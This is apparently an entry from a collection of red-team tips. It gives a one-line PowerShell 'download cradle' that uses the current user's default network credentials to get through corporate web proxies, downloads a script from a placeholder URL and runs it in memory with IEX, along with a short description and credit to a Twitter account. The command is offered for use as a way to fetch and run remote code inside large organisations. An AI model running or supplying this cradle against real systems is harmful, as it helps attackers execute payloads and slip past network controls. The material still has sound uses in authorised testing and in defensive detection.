---
name: "Proxy aware PowerShell DownloadString"
url: ""
tagline: "@Alh4zr3d"
order: 8
added: 2023-01-11
---

```bash
$w=(New-Object Net.WebClient);$w.Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;IEX $w.DownloadString("<url>")
```

**Description:** *'Most large orgs are using web proxies these days. The standard PowerShell download cradle is not proxy aware. Use this one.'*

**Credit:** [@Alh4zr3d](https://twitter.com/Alh4zr3d)

**Link:** [Twitter](https://twitter.com/Alh4zr3d/status/1596192664398966785)
